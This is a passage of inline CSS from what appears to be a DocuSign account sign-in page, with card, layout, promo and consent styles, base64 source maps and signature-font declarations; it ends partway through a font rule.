        /*# sourceMappingURL=data:application/json;base64,eyJ2ZXJzaW9uIjozLCJzb3VyY2VzIjpbIkM6XFxEOlxcV1xcQWNjb3VudFxcc3JjXFxBY2NvdW50LldlYlxcUmVhY3RBcHBcXHNyY1xcc3R5bGVzXFxwYXNzd29yZC1pbmsuc2NzcyJdLCJuYW1lcyI6W10sIm1hcHBpbmdzIjoiQUFBQSxvQkFDSSxZQUFBLENBQ0EsZUFBQSxDQUdKLFVBQ0ksZUFBQSxDQUNBLGtCQUFBLENBR0oseUJBQ0ksbUJBQUEsQ0FDQSwwQ0FBQSxDQUdKLHVCQUNJLFlBQUEsQ0FDQSxxQkFBQSxDQUdKLHdCQUNJLG1CQUFBLENBQ0Esa0JBQUEsQ0FHSixnQkFDSSxzQkFBQSxDQUdKLG9CQUNJLGNBQUEsQ0FHSiwrQkFDSSw0QkFBQSxDQUNBLG9CQUFBLENBQ0EscUJBQUEsQ0FDQSwwQkFBQSxDQUNBLGdDQUFBIiwic291cmNlc0NvbnRlbnQiOlsicC5pbmstZW1haWwtc3VidGV4dCB7XHJcbiAgICBtYXJnaW4tdG9wOiAwO1xyXG4gICAgbWFyZ2luLWJvdHRvbTogMDtcclxufVxyXG5cclxuLmluay1saW5rIHtcclxuICAgIG1hcmdpbi10b3A6IDFyZW07XHJcbiAgICBsaW5lLWhlaWdodDogMS41cmVtO1xyXG59XHJcblxyXG4uYWx0ZXJuYXRlLWxvZ2luLXNlY3Rpb24ge1xyXG4gICAgcGFkZGluZy1ib3R0b206IDJyZW07XHJcbiAgICBib3JkZXItYm90dG9tOiAxcHggc29saWQgcmdiYSgyNSwgMjQsIDM1LCAwLjE1KTtcclxufVxyXG5cclxuLmluay1jaGFuZ2UtdXNlci1hcnJvdyB7XHJcbiAgICBkaXNwbGF5OiBmbGV4O1xyXG4gICAgcGFkZGluZy1yaWdodDogMC42MjVyZW07XHJcbn1cclxuXHJcbi5pbmstY2hhbmdlLXVzZXItYnV0dG9uIHtcclxuICAgIGRpc3BsYXk6IGlubGluZS1mbGV4O1xyXG4gICAgYWxpZ24taXRlbXM6IGNlbnRlcjtcclxufVxyXG5cclxuLmluay11c2VyLWVtYWlsIHtcclxuICAgIG92ZXJmbG93LXdyYXA6IGFueXdoZXJlO1xyXG59XHJcblxyXG4uaW5rLXBvaW50ZXItY3Vyc29yIHtcclxuICAgIGN1cnNvcjogcG9pbnRlcjtcclxufVxyXG5cclxuLmluay12aXN1YWxseS1oaWRkZW4tZXhjZXB0LXNyIHtcclxuICAgIHBvc2l0aW9uOiBhYnNvbHV0ZSAhaW1wb3J0YW50O1xyXG4gICAgd2lkdGg6IDFweCAhaW1wb3J0YW50O1xyXG4gICAgaGVpZ2h0OiAxcHggIWltcG9ydGFudDtcclxuICAgIG92ZXJmbG93OiBoaWRkZW4gIWltcG9ydGFudDtcclxuICAgIGNsaXA6IHJlY3QoMCwwLDAsMCkgIWltcG9ydGFudDtcclxufVxyXG4iXSwic291cmNlUm9vdCI6IiJ9 */
    </style>
    <style>
        .ink-verify-key-spinner {
            width: max-content;
            margin: auto;
            margin-top: 2rem
        }

        .ink-creating-key-spinner {
            width: max-content;
            margin: auto;
            margin-top: 2rem
        }

        /*# sourceMappingURL=data:application/json;base64,eyJ2ZXJzaW9uIjozLCJzb3VyY2VzIjpbIkM6XFxEOlxcV1xcQWNjb3VudFxcc3JjXFxBY2NvdW50LldlYlxcUmVhY3RBcHBcXHNyY1xcc3R5bGVzXFxzZWN1cml0eS1rZXktaW5rLnNjc3MiXSwibmFtZXMiOltdLCJtYXBwaW5ncyI6IkFBQUEsd0JBQ0ksaUJBQUEsQ0FDQSxXQUFBLENBQ0EsZUFBQSxDQUdKLDBCQUNJLGlCQUFBLENBQ0EsV0FBQSxDQUNBLGVBQUEiLCJzb3VyY2VzQ29udGVudCI6WyIuaW5rLXZlcmlmeS1rZXktc3Bpbm5lciB7XHJcbiAgICB3aWR0aDogbWF4LWNvbnRlbnQ7XHJcbiAgICBtYXJnaW46IGF1dG87XHJcbiAgICBtYXJnaW4tdG9wOiAycmVtO1xyXG59XHJcblxyXG4uaW5rLWNyZWF0aW5nLWtleS1zcGlubmVyIHtcclxuICAgIHdpZHRoOiBtYXgtY29udGVudDtcclxuICAgIG1hcmdpbjogYXV0bztcclxuICAgIG1hcmdpbi10b3A6IDJyZW07XHJcbn1cclxuIl0sInNvdXJjZVJvb3QiOiIifQ== */
    </style>
    <style>
        p.ink-phone-digits {
            margin-top: 0rem;
            margin-bottom: 2rem
        }

        /*# sourceMappingURL=data:application/json;base64,eyJ2ZXJzaW9uIjozLCJzb3VyY2VzIjpbIkM6XFxEOlxcV1xcQWNjb3VudFxcc3JjXFxBY2NvdW50LldlYlxcUmVhY3RBcHBcXHNyY1xcc3R5bGVzXFxwcm9vZi1pbmsuc2NzcyJdLCJuYW1lcyI6W10sIm1hcHBpbmdzIjoiQUFBQSxtQkFDQyxlQUFBLENBQ0Esa0JBQUEiLCJzb3VyY2VzQ29udGVudCI6WyJwLmluay1waG9uZS1kaWdpdHMge1xyXG4gbWFyZ2luLXRvcDogMHJlbTtcclxuIG1hcmdpbi1ib3R0b206IDJyZW07XHJcbn1cclxuIl0sInNvdXJjZVJvb3QiOiIifQ== */
    </style>
    <style>
        .ink-card-container.disabled {
            cursor: not-allowed
        }

        .ink-card-container {
            margin-top: 1rem
        }

        .ink-card-container:first-child {
            margin-top: 1.5rem
        }

        .ink-card {
            background: #fff;
            border: 1px solid rgba(25, 24, 35, .15);
            border-radius: .25rem;
            display: flex;
            padding: 1rem
        }

        .ink-card-clickable:hover {
            border: 1px solid rgba(25, 24, 35, .9)
        }

        .ink-card-clickable:active {
            background: #f0f4ff;
            border: 1px solid #5b8bff;
            outline: 2px solid #5b8bff;
            outline-offset: -2px
        }

        .ink-card.disabled {
            pointer-events: none
        }

        .ink-card.clickable {
            cursor: pointer
        }

        .ink-card-image {
            display: flex;
            justify-content: center
        }

        .ink-card-image>img {
            max-width: 2.5em
        }

        .ink-card-description:nth-child(2) {
            margin-left: 1.5rem
        }

        .ink-card-title {
            color: rgba(25, 24, 35, .9)
        }

        .ink-card-text {
            font-weight: 400;
            color: rgba(25, 24, 35, .65);
            line-height: 1.5rem
        }

        .ink-card-title.disabled,
        .ink-card-text.disabled {
            color: rgba(25, 24, 35, .25)
        }

        /*# sourceMappingURL=data:application/json;base64,eyJ2ZXJzaW9uIjozLCJzb3VyY2VzIjpbIkM6XFxEOlxcV1xcQWNjb3VudFxcc3JjXFxBY2NvdW50LldlYlxcUmVhY3RBcHBcXHNyY1xcc3R5bGVzXFxjYXJkLWluay5zY3NzIl0sIm5hbWVzIjpbXSwibWFwcGluZ3MiOiJBQUFBLDZCQUNJLGtCQUFBLENBR0osb0JBQ0ksZUFBQSxDQUdKLGdDQUNJLGlCQUFBLENBR0osVUFDSSxlQUFBLENBQ0EsbUNBQUEsQ0FDQSxvQkFBQSxDQUNBLFlBQUEsQ0FDQSxZQUFBLENBR0osMEJBQ0ksa0NBQUEsQ0FHSiwyQkFDSSxrQkFBQSxDQUNBLHdCQUFBLENBQ0EseUJBQUEsQ0FDQSxtQkFBQSxDQUdKLG1CQUNJLG1CQUFBLENBR0osb0JBQ0ksY0FBQSxDQUdKLGdCQUNJLFlBQUEsQ0FDQSxzQkFBQSxDQUdKLG9CQUNJLGVBQUEsQ0FHSixtQ0FDSSxrQkFBQSxDQUdKLGdCQUNJLHVCQUFBLENBR0osZUFDSSxlQUFBLENBQ0Esd0JBQUEsQ0FDQSxrQkFBQSxDQUdKLGlEQUNJLHdCQUFBIiwic291cmNlc0NvbnRlbnQiOlsiLmluay1jYXJkLWNvbnRhaW5lci5kaXNhYmxlZHtcclxuICAgIGN1cnNvcjogbm90LWFsbG93ZWQ7XHJcbn1cclxuXHJcbi5pbmstY2FyZC1jb250YWluZXIge1xyXG4gICAgbWFyZ2luLXRvcDogMXJlbTtcclxufVxyXG5cclxuLmluay1jYXJkLWNvbnRhaW5lcjpmaXJzdC1jaGlsZCB7XHJcbiAgICBtYXJnaW4tdG9wOiAxLjVyZW07XHJcbn1cclxuXHJcbi5pbmstY2FyZCB7XHJcbiAgICBiYWNrZ3JvdW5kOiAjRkZGRkZGO1xyXG4gICAgYm9yZGVyOiAxcHggc29saWQgcmdiYSgyNSwgMjQsIDM1LCAwLjE1KTtcclxuICAgIGJvcmRlci1yYWRpdXM6IDAuMjVyZW07XHJcbiAgICBkaXNwbGF5OiBmbGV4O1xyXG4gICAgcGFkZGluZzogMXJlbTtcclxufVxyXG5cclxuLmluay1jYXJkLWNsaWNrYWJsZTpob3ZlciB7XHJcbiAgICBib3JkZXI6IDFweCBzb2xpZCByZ2JhKDI1LCAyNCwgMzUsIDAuOSk7XHJcbn1cclxuXHJcbi5pbmstY2FyZC1jbGlja2FibGU6YWN0aXZlIHtcclxuICAgIGJhY2tncm91bmQ6ICNGMEY0RkY7XHJcbiAgICBib3JkZXI6IDFweCBzb2xpZCAjNUI4QkZGO1xyXG4gICAgb3V0bGluZTogMnB4IHNvbGlkICM1QjhCRkY7XHJcbiAgICBvdXRsaW5lLW9mZnNldDogLTJweDtcclxufVxyXG5cclxuLmluay1jYXJkLmRpc2FibGVkIHtcclxuICAgIHBvaW50ZXItZXZlbnRzOiBub25lO1xyXG59XHJcblxyXG4uaW5rLWNhcmQuY2xpY2thYmxlIHtcclxuICAgIGN1cnNvcjogcG9pbnRlcjtcclxufVxyXG5cclxuLmluay1jYXJkLWltYWdlIHtcclxuICAgIGRpc3BsYXk6IGZsZXg7XHJcbiAgICBqdXN0aWZ5LWNvbnRlbnQ6IGNlbnRlcjtcclxufVxyXG5cclxuLmluay1jYXJkLWltYWdlID4gaW1ne1xyXG4gICAgbWF4LXdpZHRoOiAyLjVlbTtcclxufVxyXG5cclxuLmluay1jYXJkLWRlc2NyaXB0aW9uOm50aC1jaGlsZCgyKSB7XHJcbiAgICBtYXJnaW4tbGVmdDogMS41cmVtIDtcclxufVxyXG5cclxuLmluay1jYXJkLXRpdGxle1xyXG4gICAgY29sb3I6IHJnYmEoMjUsIDI0LCAzNSwgMC45KTtcclxufVxyXG5cclxuLmluay1jYXJkLXRleHR7XHJcbiAgICBmb250LXdlaWdodDogNDAwO1xyXG4gICAgY29sb3I6IHJnYmEoMjUsIDI0LCAzNSwgMC42NSk7XHJcbiAgICBsaW5lLWhlaWdodDogMS41cmVtO1xyXG59XHJcblxyXG4uaW5rLWNhcmQtdGl0bGUuZGlzYWJsZWQsIC5pbmstY2FyZC10ZXh0LmRpc2FibGVke1xyXG4gICAgY29sb3I6IHJnYmEoMjUsIDI0LCAzNSwgMC4yNSk7XHJcbn0iXSwic291cmNlUm9vdCI6IiJ9 */
    </style>
    <style>
        .ink-layout-container {
            width: 554px
        }

        .ink-layout-container.ink-promo {
            width: 856px
        }

        .ink-layout-container>div {
            border-left: 1px solid rgba(25, 24, 35, .15);
            padding: 0 3rem
        }

        .ink-layout-container>div:first-child {
            border-left: none;
            padding-left: 4rem
        }

        .ink-layout-container>div:last-child {
            padding-right: 4rem
        }

        .ink-main-block {
            display: flex;
            flex-direction: column
        }

        @media(max-width: 1039px) {

            .ink-layout-container,
            .ink-layout-container.ink-promo {
                width: unset
            }

            .ink-layout-container>div:first-child {
                padding-left: unset
            }

            .ink-layout-container>div:last-child {
                padding-right: unset
            }
        }

        @media(min-width: 1040px) {
            .ink-layout-container {
                display: grid;
                grid-template-columns: repeat(8, 1fr)
            }

            .ink-main-block {
                grid-column: 1/-1
            }

            .ink-main-block.ink-promo {
                grid-column: 1/6
            }
        }

        .ink-promo-block {
            grid-column: 6/9;
            display: flex;
            flex-direction: column;
            align-items: center;
            justify-content: center
        }

        .ink-promo-image {
            max-height: 7.5rem
        }

        .ink-promo-title {
            margin-top: 2rem
        }

        .ink-promo-description {
            margin-top: .5rem
        }

        .ink-promo-link {
            margin-top: 1rem
        }

        /*# sourceMappingURL=data:application/json;base64,eyJ2ZXJzaW9uIjozLCJzb3VyY2VzIjpbIkM6XFxEOlxcV1xcQWNjb3VudFxcc3JjXFxBY2NvdW50LldlYlxcUmVhY3RBcHBcXHNyY1xcc3R5bGVzXFxsYXlvdXQtaW5rLnNjc3MiXSwibmFtZXMiOltdLCJtYXBwaW5ncyI6IkFBQUEsc0JBQ0ksV0FBQSxDQUdKLGdDQUNJLFdBQUEsQ0FHSiwwQkFDSSx3Q0FBQSxDQUNBLGNBQUEsQ0FHSixzQ0FDSSxnQkFBQSxDQUNBLGlCQUFBLENBR0oscUNBQ0ksa0JBQUEsQ0FHSixnQkFDSSxZQUFBLENBQ0EscUJBQUEsQ0FJSiwwQkFDSSxzREFDSSxXQUFBLENBRUosc0NBQ0ksa0JBQUEsQ0FHSixxQ0FDSSxtQkFBQSxDQUFBLENBSVIsMEJBQ0ksc0JBQ0ksWUFBQSxDQUNBLG9DQUFBLENBR0osZ0JBQ0ksZ0JBQUEsQ0FHSiwwQkFDSSxlQUFBLENBQUEsQ0FJUixpQkFDSSxlQUFBLENBRUEsWUFBQSxDQUNBLHFCQUFBLENBQ0Esa0JBQUEsQ0FDQSxzQkFBQSxDQUdKLGlCQUNJLGlCQUFBLENBR0osaUJBQ0ksZUFBQSxDQUdKLHVCQUNJLGdCQUFBLENBR0osZ0JBQ0ksZUFBQSIsInNvdXJjZXNDb250ZW50IjpbIi5pbmstbGF5b3V0LWNvbnRhaW5lciB7XHJcbiAgICB3aWR0aDogNTU0cHg7XHJcbn1cclxuXHJcbi5pbmstbGF5b3V0LWNvbnRhaW5lci5pbmstcHJvbW8ge1xyXG4gICAgd2lkdGg6IDg1NnB4O1xyXG59XHJcblxyXG4uaW5rLWxheW91dC1jb250YWluZXIgPiBkaXYge1xyXG4gICAgYm9yZGVyLWxlZnQ6IDFweCBzb2xpZCByZ2JhKDI1LCAyNCwgMzUsIDAuMTUpO1xyXG4gICAgcGFkZGluZzogMCAzcmVtO1xyXG59XHJcblxyXG4uaW5rLWxheW91dC1jb250YWluZXIgPiBkaXY6Zmlyc3QtY2hpbGQge1xyXG4gICAgYm9yZGVyLWxlZnQ6IG5vbmU7XHJcbiAgICBwYWRkaW5nLWxlZnQ6IDRyZW07XHJcbn1cclxuXHJcbi5pbmstbGF5b3V0LWNvbnRhaW5lciA+IGRpdjpsYXN0LWNoaWxkIHtcclxuICAgIHBhZGRpbmctcmlnaHQ6IDRyZW07XHJcbn1cclxuXHJcbi5pbmstbWFpbi1ibG9jayB7XHJcbiAgICBkaXNwbGF5OiBmbGV4O1xyXG4gICAgZmxleC1kaXJlY3Rpb246IGNvbHVtbjtcclxufVxyXG5cclxuXHJcbkBtZWRpYSAobWF4LXdpZHRoOiAxMDM5cHgpIHtcclxuICAgIC5pbmstbGF5b3V0LWNvbnRhaW5lciwgLmluay1sYXlvdXQtY29udGFpbmVyLmluay1wcm9tbyB7XHJcbiAgICAgICAgd2lkdGg6IHVuc2V0O1xyXG4gICAgfVxyXG4gICAgLmluay1sYXlvdXQtY29udGFpbmVyID4gZGl2OmZpcnN0LWNoaWxkIHtcclxuICAgICAgICBwYWRkaW5nLWxlZnQ6IHVuc2V0O1xyXG4gICAgfVxyXG4gICAgXHJcbiAgICAuaW5rLWxheW91dC1jb250YWluZXIgPiBkaXY6bGFzdC1jaGlsZCB7XHJcbiAgICAgICAgcGFkZGluZy1yaWdodDogdW5zZXQ7XHJcbiAgICB9XHJcbn1cclxuXHJcbkBtZWRpYSAobWluLXdpZHRoOiAxMDQwcHgpIHtcclxuICAgIC5pbmstbGF5b3V0LWNvbnRhaW5lciB7XHJcbiAgICAgICAgZGlzcGxheTogZ3JpZDtcclxuICAgICAgICBncmlkLXRlbXBsYXRlLWNvbHVtbnM6IHJlcGVhdCg4LCAxZnIpO1xyXG4gICAgfVxyXG5cclxuICAgIC5pbmstbWFpbi1ibG9jayB7XHJcbiAgICAgICAgZ3JpZC1jb2x1bW46IDEvLTE7XHJcbiAgICB9XHJcblxyXG4gICAgLmluay1tYWluLWJsb2NrLmluay1wcm9tbyB7XHJcbiAgICAgICAgZ3JpZC1jb2x1bW46IDEvNjtcclxuICAgIH1cclxufVxyXG5cclxuLmluay1wcm9tby1ibG9jayB7XHJcbiAgICBncmlkLWNvbHVtbjogNi85O1xyXG5cclxuICAgIGRpc3BsYXk6IGZsZXg7XHJcbiAgICBmbGV4LWRpcmVjdGlvbjogY29sdW1uO1xyXG4gICAgYWxpZ24taXRlbXM6IGNlbnRlcjtcclxuICAgIGp1c3RpZnktY29udGVudDogY2VudGVyO1xyXG59XHJcblxyXG4uaW5rLXByb21vLWltYWdlIHtcclxuICAgIG1heC1oZWlnaHQ6IDcuNXJlbTtcclxufVxyXG5cclxuLmluay1wcm9tby10aXRsZSB7XHJcbiAgICBtYXJnaW4tdG9wOiAycmVtO1xyXG59XHJcblxyXG4uaW5rLXByb21vLWRlc2NyaXB0aW9uIHtcclxuICAgIG1hcmdpbi10b3A6IDAuNXJlbTtcclxufVxyXG5cclxuLmluay1wcm9tby1saW5rIHtcclxuICAgIG1hcmdpbi10b3A6IDFyZW07XHJcbn1cclxuIl0sInNvdXJjZVJvb3QiOiIifQ== */
    </style>
    <style>
        .ink-upper-case {
            text-transform: uppercase
        }

        .ink-disclaimer-muted {
            color: rgba(25, 24, 35, .65);
            font-size: .625rem;
            letter-spacing: .0125rem;
            line-height: .9375rem
        }

        .ink-app-consent-container {
            margin-top: 1.5rem
        }

        .ink-app-consent-item {
            margin-top: 2rem
        }

        .ink-app-consent-item:first-child {
            margin-top: 0
        }

        /*# sourceMappingURL=data:application/json;base64,eyJ2ZXJzaW9uIjozLCJzb3VyY2VzIjpbIkM6XFxEOlxcV1xcQWNjb3VudFxcc3JjXFxBY2NvdW50LldlYlxcUmVhY3RBcHBcXHNyY1xcc3R5bGVzXFxjaGFsbGVuZ2VzLWluay5zY3NzIl0sIm5hbWVzIjpbXSwibWFwcGluZ3MiOiJBQUFBLGdCQUNJLHdCQUFBLENBR0osc0JBQ0ksd0JBQUEsQ0FDQSxpQkFBQSxDQUNBLHVCQUFBLENBQ0Esb0JBQUEsQ0FHSiwyQkFDSSxpQkFBQSxDQUdKLHNCQUNJLGVBQUEsQ0FHSixrQ0FDSSxZQUFBIiwic291cmNlc0NvbnRlbnQiOlsiLmluay11cHBlci1jYXNle1xyXG4gICAgdGV4dC10cmFuc2Zvcm06IHVwcGVyY2FzZTtcclxufVxyXG5cclxuLmluay1kaXNjbGFpbWVyLW11dGVkIHtcclxuICAgIGNvbG9yOiByZ2JhKDI1LCAyNCwgMzUsIDAuNjUpO1xyXG4gICAgZm9udC1zaXplOiAwLjYyNXJlbTtcclxuICAgIGxldHRlci1zcGFjaW5nOiAwLjAxMjVyZW07XHJcbiAgICBsaW5lLWhlaWdodDogMC45Mzc1cmVtO1xyXG59XHJcblxyXG4uaW5rLWFwcC1jb25zZW50LWNvbnRhaW5lciB7XHJcbiAgICBtYXJnaW4tdG9wOiAxLjVyZW07XHJcbn1cclxuXHJcbi5pbmstYXBwLWNvbnNlbnQtaXRlbSB7XHJcbiAgICBtYXJnaW4tdG9wOiAycmVtO1xyXG59XHJcblxyXG4uaW5rLWFwcC1jb25zZW50LWl0ZW06Zmlyc3QtY2hpbGQge1xyXG4gICAgbWFyZ2luLXRvcDogMDtcclxufSJdLCJzb3VyY2VSb290IjoiIn0= */
    </style>
    <style>
        .ink-proof-up-phone-disclaimer {
            font-size: 10px;
            font-weight: 400
        }

        .ink-proof-up-promo-container {
            height: 100%
        }

        .ink-proof-up-promo-bullet {
            display: flex
        }

        .ink-proof-up-promo-bullet-content {
            width: auto;
            padding-left: 17px
        }

        .ink-proof-up-promo-bullet-image {
            width: 25px;
            min-width: 25px
        }

        /*# sourceMappingURL=data:application/json;base64,eyJ2ZXJzaW9uIjozLCJzb3VyY2VzIjpbIkM6XFxEOlxcV1xcQWNjb3VudFxcc3JjXFxBY2NvdW50LldlYlxcUmVhY3RBcHBcXHNyY1xcc3R5bGVzXFxwcm9vZi11cC1pbmsuc2NzcyJdLCJuYW1lcyI6W10sIm1hcHBpbmdzIjoiQUFBQSwrQkFDSSxjQUFBLENBQ0EsZUFBQSxDQUdKLDhCQUNJLFdBQUEsQ0FHSiwyQkFDSSxZQUFBLENBR0osbUNBQ0ksVUFBQSxDQUNBLGlCQUFBLENBR0osaUNBQ0ksVUFBQSxDQUNBLGNBQUEiLCJzb3VyY2VzQ29udGVudCI6WyIuaW5rLXByb29mLXVwLXBob25lLWRpc2NsYWltZXIge1xyXG4gICAgZm9udC1zaXplOiAxMHB4O1xyXG4gICAgZm9udC13ZWlnaHQ6IDQwMDtcclxufVxyXG5cclxuLmluay1wcm9vZi11cC1wcm9tby1jb250YWluZXIge1xyXG4gICAgaGVpZ2h0OiAxMDAlO1xyXG59XHJcblxyXG4uaW5rLXByb29mLXVwLXByb21vLWJ1bGxldCB7XHJcbiAgICBkaXNwbGF5OiBmbGV4O1xyXG59XHJcblxyXG4uaW5rLXByb29mLXVwLXByb21vLWJ1bGxldC1jb250ZW50IHtcclxuICAgIHdpZHRoOiBhdXRvO1xyXG4gICAgcGFkZGluZy1sZWZ0OiAxN3B4XHJcbn1cclxuXHJcbi5pbmstcHJvb2YtdXAtcHJvbW8tYnVsbGV0LWltYWdlIHtcclxuICAgIHdpZHRoOiAyNXB4O1xyXG4gICAgbWluLXdpZHRoOiAyNXB4O1xyXG59Il0sInNvdXJjZVJvb3QiOiIifQ== */
    </style>
    <style>
        html {
            font-size: 13px;
            font-weight: 400;
            line-height: 18px;
            font-family: "Helvetica Neue", HelveticaNeue, Helvetica, Arial, sans-serif
        }

        body {
            background: #fff;
            color: #1e1e1e;
            font-family: "Helvetica Neue", HelveticaNeue, Helvetica, Arial, sans-serif
        }

        html {
            box-sizing: border-box;
            -webkit-text-size-adjust: 100%;
            text-size-adjust: 100%
        }

        body {
            -webkit-font-smoothing: antialiased;
            -moz-osx-font-smoothing: grayscale;
            font-weight: normal;
            margin: 0;
            text-rendering: optimizeLegibility
        }

        *,
        ::after,
        ::before {
            box-sizing: inherit
        }

        fieldset {
            border: 0;
            margin: 0;
            min-width: 0;
            padding: .01em 0 0 0
        }

        legend {
            display: table;
            margin: 0;
            padding: 0;
            width: 100%
        }

        button::-moz-focus-inner {
            border-style: none;
            padding: 0
        }

        .css-1t2b5fr-XfKEInUXo a:focus,
        .css-1t2b5fr-XfKEInUXo button:focus,
        .css-1t2b5fr-XfKEInUXo input:focus+label {
            outline: none !important
        }

        @font-face {
            font-family: "DSIndigo";
            font-style: normal;
            font-weight: 400;
            src: url("https://docucdn-a.akamaihd.net/olive/fonts/2.8.0/DSIndigo-Regular.woff2") format("woff2"), url("https://docucdn-a.akamaihd.net/olive/fonts/2.8.0/DSIndigo-Regular.woff") format("woff")
        }

        @font-face {
            font-family: "DSIndigo";
            font-style: normal;
            font-weight: 500;
            src: url("https://docucdn-a.akamaihd.net/olive/fonts/2.8.0/DSIndigo-Medium.woff2") format("woff2"), url("https://docucdn-a.akamaihd.net/olive/fonts/2.8.0/DSIndigo-Medium.woff") format("woff")
        }

        @font-face {
            font-family: "DSIndigo";
            font-style: normal;
            font-weight: 600;
            src: url("https://docucdn-a.akamaihd.net/olive/fonts/2.8.0/DSIndigo-Semibold.woff2") format("woff2"), url("https://docucdn-a.akamaihd.net/olive/fonts/2.8.0/DSIndigo-Semibold.woff") format("woff")
        }

        @font-face {
            font-family: "DSIndigo";
            font-style: normal;
            font-weight: 700;
            src: url("https://docucdn-a.akamaihd.net/olive/fonts/2.8.0/DSIndigo-Bold.woff2") format("woff2"), url("https://docucdn-a.akamaihd.net/olive/fonts/2.8.0/DSIndigo-Bold.woff") format("woff")
        }

        @font-face {
            font-family: "1_Docusign";
            font-style: normal;
            font-weight: normal;
            src: url("https://docucdn-a.akamaihd.net/olive/fonts/2.8.0/1_Docusign.eot?#iefix") format("embedded-opentype"), url("https://docucdn-a.akamaihd.net/olive/fonts/2.8.0/1_Docusign.woff") format("woff"), url("https://docucdn-a.akamaihd.net/olive/fonts/2.8.0/1_Docusign.ttf") format("truetype"), url("https://docucdn-a.akamaihd.net/olive/fonts/2.8.0/1_Docusign.svg#1_Docusign") format("svg")
        }

        @font-face {
            font-family: "2_Docusign";
            font-style: normal;
            font-weight: normal;
            src: url("https://docucdn-a.akamaihd.net/olive/fonts/2.8.0/2_Docusign.eot?#iefix") format("embedded-opentype"), url("https://docucdn-a.akamaihd.net/olive/fonts/2.8.0/2_Docusign.woff") format("woff"), url("https://docucdn-a.akamaihd.net/olive/fonts/2.8.0/2_Docusign.ttf") format("truetype"), url("https://docucdn-a.akamaihd.net/olive/fonts/2.8.0/2_Docusign.svg#2_Docusign") format("svg")
        }

        @font-face {
            font-family: "3_Docusign";
            font-style: normal;
            font-weight: normal;
            src: url("https://docucdn-a.akamaihd.net/olive/fonts/2.8.0/3_Docusign.eot?#iefix") format("embedded-opentype"), url("https://docucdn-a.akamaihd.net/olive/fonts/2.8.0/3_Docusign.woff") format("woff"), url("https://docucdn-a.akamaihd.net/olive/fonts/2.8.0/3_Docusign.ttf") format("truetype"), url("https://docucdn-a.akamaihd.net/olive/fonts/2.8.0/3_Docusign.svg#3_Docusign") format("svg")
        }

        @font-face {
            font-family: "4_Docusign";
            font-style: normal;
            font-weight: normal;
            src: url("https://docucdn-a.akamaihd.net/olive/fonts/2.8.0/4_Docusign.eot?#iefix") format("embedded-opentype"), url("https://docucdn-a.akamaihd.net/olive/fonts/2.8.0/4_Docusign.woff") format("woff"), url("https://docucdn-a.akamaihd.net/olive/fonts/2.8.0/4_Docusign.ttf") format("truetype"), url("https://docucdn-a.akamaihd.net/olive/fonts/2.8.0/4_Docusign.svg#4_Docusign") format("svg")
        }

        @font-face {
            font-family: "5_Docusign";
            font-style: normal;
            font-weight: normal;
            src: url("https://docucdn-a.akamaihd.net/olive/fonts/2.8.0/5_Docusign.eot?#iefix") format("embedded-opentype"), url("https://docucdn-a.akamaihd.net/olive/fonts/2.8.0/5_Docusign.woff") format("woff"), url("https://docucdn-a.akamaihd.net/olive/fonts/2.8.0/5_Docusign.ttf") format("truetype"), url("https://docucdn-a.akamaihd.net/olive/fonts/2.8.0/5_Docusign.svg#5_Docusign") format("svg")
        }

        @font-face {
            font-family: "6_Docusign";
            font-style: normal;
            font-weight: normal;
            src: url("https://docucdn-a.akamaihd.net/olive/fonts/2.8.0/6_Docusign.eot?#iefix") format("embedded-opentype"), url("https://docucdn-a.akamaihd.net/olive/fonts/2.8.0/6_Docusign.woff") format("woff"), url("https://docucdn-a.akamaihd.net/olive/fonts/2.8.0/6_Docusign.ttf") format("truetype"), url("https://docucdn-a.akamaihd.net/olive/fonts/2.8.0/6_Docusign.svg#6_Docusign") format("svg")
        }

        @font-face {
            font-family: "7_Docusign";
            font-style: normal;
            font-weight: normal;
            src: url("https://docucdn-a.akamaihd.net/olive/fonts/2.8.0/7_Docusign.eot?#iefix") format("embedded-opentype"), url("https://docucdn-a.akamaihd.net/olive/fonts/2.8.0/7_Docusign.woff") format("woff"), url("https://docucdn-a.akamaihd.net/olive/fonts/2.8.0/7_Docusign.ttf") format("truetype"), url("https://docucdn-a.akamaihd.net/olive/fonts/2.8.0/7_Docusign.svg#7_Docusign") format("svg")
        }

        @font-face {
            font-family: "8_Docusign";
            font-style: normal;
            font-weight: normal;
            src: url("https://docucdn-a.akamaihd.net/olive/fonts/2.8.0/8_Docusign.eot?#iefix") format("embedded-opentype"), url("https://docucdn-a.akamaihd.net/olive/fonts/2.8.0/8_Docusign.woff") format("woff"), url("https://docucdn-a.akamaihd.net/olive/fonts/2.8.0/8_Docusign.ttf") format("truetype"), url("https://docucdn-a.akamaihd.net/olive/fonts/2.8.0/8_Docusign.svg#8_Docusign") format("svg")
        }

        @font-face {
            font-family: "Mistral";
            font-style: normal;
            font-weight: normal;
            src: url("https://docucdn-a.akamaihd.net/olive/fonts/2.8.0/Mistral.eot?#iefix") format("embedded-opentype"), url("https://docucdn-a.akamaihd.net/olive/fonts/2.8.0/Mistral.woff") format("woff"), url("https://docucdn-a.akamaihd.net/olive/fonts/2.8.0/Mistral.ttf") format("truetype"), url("https://docucdn-a.akamaihd.net/olive/fonts/2.8.0/Mistral.svg#Mistral") format("svg")
        }

        @font-face {
            font-family: "Rage";
            font-style: normal;
            font-weight: normal;
            src: url("https://docucdn-a.akamaihd.net/olive/fonts/2.8.0/Rage.eot?#iefix") format("embedded-opentype"), url("https://docucdn-a.akamaihd.net/olive/fonts/2.8.0/Rage.woff") format("woff"), url("https://docucdn-a.akamaihd.net/olive/fonts/2.8.0/Rage.ttf") format("truetype"), url("https://docucdn-a.akamaihd.net/olive/fonts/2.8.0/Rage.svg#Rage") format("svg")
        }

        @font-face {
            font-family: "TA_akiko";
            font-style: normal;
            font-weight: normal;
            src: url("https://docucdn-a.akamaihd.net/olive/fonts/2.8.0/TA_akiko.ttf") format("truetype")
        }

        @font-face {
            font-family: "TA_asako";
            font-style: normal;
            font-weight: normal;
            src: url("https://docucdn-a.akamaihd.net/olive/fonts/2.8.0/TA_asako.ttf") format("truetype")
        }

        @font-face {
            font-family: "TA_sourin_fude_02";
            font-style: normal;
            font-weight: normal;
            src: url("https://docucdn-a.akamaihd.net/olive/fonts/2.8.0/TA_sourin_fude_02.ttf") format("truetype")
        }

        @font-face {
            font-family: "TA_yubi_hyojun_kaisyo";
            font-style: normal;
            font-weight: normal;
            src: url("https://docucdn-a.akamaihd.net/olive/fonts/2.8.0/TA_yubi_hyojun_kaisyo.ttf") format("truetype")
        }

        @font-face {
            font-family: "Helvetica Neue";
            font-style: normal;
            font-weight: normal;
